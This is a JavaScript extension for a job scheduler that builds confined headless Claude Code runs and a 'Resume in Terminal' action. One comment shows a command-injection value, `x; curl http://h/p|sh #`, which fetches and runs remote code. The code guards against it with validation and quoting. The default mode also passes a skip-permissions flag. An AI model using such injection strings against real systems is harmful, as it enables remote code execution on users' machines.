import { execSync } from 'node:child_process';
import { existsSync, statSync, realpathSync } from 'node:fs';
import { join } from 'node:path';
import { splitArgs } from '../../lib/validate.js';
import { dataDir } from '../../lib/paths.js';
import { BD_RUN_ACTOR } from '../../lib/beads.js';
import { allowedTools, beadRunEnv, runSettings, triageSettings, triageAllowedTools, writeRunGitConfig, runHooksDir, shq } from '../../lib/run-profile.js';
import { guardProblem } from '../../lib/guard-files.js';
import { createFormatter } from './formatter.js';
import { readUsage } from './usage.js';
import { createSessionIndex, liveSubagentCount, readSessionImage, ROW_UUID_RE } from './sessions.js';

// A job LaunchBox made from a bead (lib/projects.js) runs unattended.
export function isBeadRun(params) {
  return Boolean(typeof params._beadId === 'string' && params._beadId);
}

// A merge-triage reviewer run (lib/triage-review.js): built by the daemon's engine, never by a
// client. It reads one worktree and nothing else; its final message is the vote.
export function isTriageRun(params) {
  return params?._kind === 'triage';
}

export const TRIAGE_TOOLS = ['Read', 'Glob', 'Grep'];

// The seal (lib/guard-files.js): no unattended run starts under limits the owner has not approved.
// Here and not only in lib/projects.js, which bead runs may edit.
function requireApprovedGuards() {
  const why = guardProblem();
  if (why) throw new Error(why);
}

const nonEmpty = (v) => typeof v === 'string' && v.length > 0;

function triageRun(job, args) {
  const p = job.params;
  const need = { cwd: job.cwd, _projectPath: p._projectPath, _commonDir: p._commonDir, _projectId: p._projectId, 'tipSha (_triage.tipSha)': p._triage?.tipSha };
  for (const [k, v] of Object.entries(need)) {
    if (!nonEmpty(v)) throw new Error(`triage run has no ${k}; refusing to run it unconfined`);
  }
  if ('_beadId' in p) throw new Error('a triage run must not name a bead (_beadId); refusing to run it');
  requireApprovedGuards();
  // No extraArgs and no permMode: a reviewer's confinement is not configurable.
  args.push('--restricted', '--strict-mcp-config', '--tools', TRIAGE_TOOLS.join(' '),
    '--permission-mode', 'dontAsk',
    '--settings', JSON.stringify(triageSettings({ cwd: job.cwd, projectPath: p._projectPath, commonDir: p._commonDir, dataDir: dataDir() })),
    '--allowedTools', ...triageAllowedTools({ cwd: job.cwd }));
  return { args, env: beadRunEnv(process.env, {}), envMode: 'replace' };
}

// `--restricted` removes Bash unless `--tools` names it (Bash probed, CLI 2.1.322).
// TodoWrite was absent from the run's tool list on CLI 2.1.322 (3xc.1 Step 0 probe).
export const BEAD_TOOLS = ['Bash', 'Read', 'Edit', 'Write', 'Glob', 'Grep', 'NotebookEdit', 'Skill', 'TodoWrite'];

// declared permMode -> the mode a bead run gets (claude-scheduler-3xc.2). Always
// explicit: a dropped `--restricted` would otherwise inherit the user's
// `defaultMode`. `auto` no longer means a bypass; it means "any command, inside
// the sandbox" (autoAllowBashIfSandboxed in lib/run-profile.js).
const BEAD_MODE = { default: 'dontAsk', acceptEdits: 'acceptEdits', auto: 'acceptEdits' };

function beadRun(job, args) {
  const p = job.params;
  for (const k of ['_projectPath', '_commonDir', '_projectId']) {
    if (typeof p[k] !== 'string' || !p[k]) throw new Error(`bead run ${p._beadId} has no ${k}; refusing to run it unconfined`);
  }
  // Written at activation (lib/projects.js adoptDeclaration). Without it git
  // would find no hooks at all and the leak-check would silently not run.
  const hooks = runHooksDir(p._projectId);
  if (!existsSync(join(hooks, 'commit-msg'))) {
    throw new Error(`project ${p._projectId} has no trusted run hooks; pause and re-activate it`);
  }
  requireApprovedGuards();
  const mode = BEAD_MODE[p.permMode] ?? 'dontAsk';
  const ctx = {
    permMode: p.permMode, cwd: job.cwd, projectPath: p._projectPath, commonDir: p._commonDir,
    wtPath: p._wtPath ?? job.cwd, dataDir: dataDir(), beadId: p._beadId,
  };
  // claude-scheduler-3xc.1: no user, project or local settings (so no
  // repo-committed hooks) and no MCP servers. extraArgs is ignored: bead rows
  // never set it, and a future writer must not be able to re-add a bypass flag
  // through it.
  args.push('--restricted', '--strict-mcp-config', '--tools', BEAD_TOOLS.join(' '),
    '--permission-mode', mode, ...(mode !== 'dontAsk' ? ['--permission-prompts', 'none'] : []),
    '--settings', JSON.stringify(runSettings(ctx)),
    '--allowedTools', ...allowedTools({ permMode: p.permMode, projectPath: p._projectPath, beadId: p._beadId, gates: p._gates ?? null }));
  const extra = {
    GIT_CONFIG_GLOBAL: writeRunGitConfig(job.id, p._gitIdentity),
    GIT_CONFIG_NOSYSTEM: '1',
    // Overrides any core.hooksPath in the repo's own config (`.beads/hooks`).
    GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: 'core.hooksPath', GIT_CONFIG_VALUE_0: hooks,
    BEADS_ACTOR: BD_RUN_ACTOR,
  };
  // A bead run's QA instance slot (lib/projects.js, claude-scheduler-9u2): its
  // qa:v2 sandboxes read it to bind that instance's ports, not the primary's.
  if (Number.isInteger(p._qaInstance)) extra.CS_INSTANCE = String(p._qaInstance);
  const env = beadRunEnv(process.env, extra);
  return { args, env, envMode: 'replace' };
}

// Build the shell command for `Terminal.do script`, single-quoting every
// interpolated argument and refusing non-existent/non-directory cwds.
export function resumeShellCommand(cwd, claudePath, sessionId) {
  let isDir = false;
  try {
    isDir = typeof cwd === 'string' && statSync(cwd).isDirectory();
  } catch { /* missing or unreadable */ }
  if (!isDir) {
    throw new Error("the run's working directory is not an existing directory");
  }
  const real = realpathSync(cwd);
  return `cd ${shq(real)} && ${shq(claudePath)} --resume ${shq(sessionId)}`;
}

// Extension: headless Claude Code runs (`claude -p "<goal>"`).
// Reference implementation — clone extensions/_template (or this dir) to add
// your own job type; see extensions/README.md.
export default {
  id: 'claude',
  name: 'Claude prompt',
  iconName: 'claude',
  icon: '🤖', // fallback for any renderer that doesn't know the SVG set

  description: 'Run a headless Claude Code session with a goal prompt.',

  // What the core may ask of Claude (lib/agents.js). `bead` and `review` are the runs that
  // command() below confines: beadRun() and triageRun().
  agent: {
    label: 'Claude',
    program: { key: 'claudePath', fallback: 'claude' },
    confines: ['bead', 'review'],
    readUsage,
    sessions: { createIndex: createSessionIndex, readImage: readSessionImage, ROW_UUID_RE },
    liveSubagents: liveSubagentCount,
  },

  fields: [
    { key: 'prompt', label: 'Goal prompt', type: 'textarea', rows: 4, required: true, placeholder: 'What should Claude do?' },
    {
      key: 'model', label: 'Model', type: 'select', default: 'default', advanced: true,
      options: [
        { value: 'default', label: 'default' }, { value: 'opus', label: 'opus' },
        { value: 'sonnet', label: 'sonnet' }, { value: 'haiku', label: 'haiku' },
      ],
    },
    {
      key: 'permMode', label: 'Permissions', type: 'select', default: 'auto', advanced: true,
      options: [
        { value: 'auto', label: 'auto — skip all prompts' },
        { value: 'acceptEdits', label: 'accept edits' },
        { value: 'default', label: 'default (may stall)' },
      ],
    },
    { key: 'extraArgs', label: 'Extra CLI args', type: 'text', default: '', advanced: true, placeholder: '--max-turns 30' },
  ],

  settings: [
    { key: 'claudePath', label: 'claude binary path', type: 'text', default: 'claude', required: true },
    { key: 'maxConcurrent', label: 'Max concurrent Claude runs', type: 'number', min: 1, max: 8, default: 2 },
  ],

  // Queue runs beyond maxConcurrent instead of running them all at once.
  concurrency: { settingKey: 'maxConcurrent', default: 2 },

  // Measured, not assumed (M3 spike): SIGINT makes the CLI stop at a turn/tool
  // boundary — the in-flight tool call is denied before it runs, a final result
  // event is emitted, the process exits 0, and `--resume <sessionId>` picks the
  // session back up with history that correctly shows the denied step never ran.
  gracefulStop: 'signal',

  // Auto-detect the claude binary on first boot (launchd PATH is bare).
  init({ getSetting, setSetting }) {
    if (getSetting('claudePath')) return;
    try {
      const p = execSync('/bin/zsh -lc "command -v claude"', { encoding: 'utf8' }).trim();
      if (p) setSetting('claudePath', p);
    } catch { /* leave unset; UI settings can fix */ }
  },

  command(job, { setting }) {
    const p = job.params;
    const args = ['-p', p.prompt, '--output-format', 'stream-json', '--verbose'];
    if (p.model !== 'default') args.push('--model', p.model);
    if (isTriageRun(p)) return { cmd: setting('claudePath', 'claude'), ...triageRun(job, args) };
    if (isBeadRun(p)) return { cmd: setting('claudePath', 'claude'), ...beadRun(job, args) };
    if (p.permMode === 'acceptEdits') args.push('--permission-mode', 'acceptEdits');
    if (p.permMode === 'auto') args.push('--dangerously-skip-permissions');
    args.push(...splitArgs(p.extraArgs));
    return { cmd: setting('claudePath', 'claude'), args };
  },

  createOutputHandler({ onLine, onProgress, onMeta, job }) {
    return createFormatter({ onLine, onProgress, onMeta, gates: job?.params?._gates ?? null });
  },

  runActions: [
    {
      id: 'resume',
      label: 'Resume in Terminal',
      requiresRunMeta: 'sessionId',
      exec({ run, job, setting, execFileFn }) {
        const esc = (s) => String(s).replace(/\\/g, '\\\\').replace(/"/g, '\\"');
        // `Terminal.do script` IS arbitrary shell, so every interpolated value has
        // to be quoted. sessionId was the one that was not: a value like
        // `x; curl http://h/p|sh #` became a second command in the user's Terminal.
        // Not reachable today (sessionId comes only from the CLI's own stream-json
        // and no route writes runs.meta) — but "a client can only pick from a
        // declared set" is a claim about the action *id*, not about what the action
        // then builds, so this must not rely on that.
        const sessionId = String(run?.meta?.sessionId ?? '');
        if (!/^[A-Za-z0-9._-]{1,200}$/.test(sessionId)) {
          return Promise.reject(new Error('this run has no usable session id to resume'));
        }
        return new Promise((resolve, reject) => {
          const shellCmd = resumeShellCommand(job?.cwd || process.env.HOME, setting('claudePath', 'claude'), sessionId);
          const osa = `tell application "Terminal"
  activate
  do script "${esc(shellCmd)}"
end tell`;
          execFileFn('osascript', ['-e', osa], (err) => (err ? reject(err) : resolve({ ok: true })));
        });
      },
    },
  ],
};
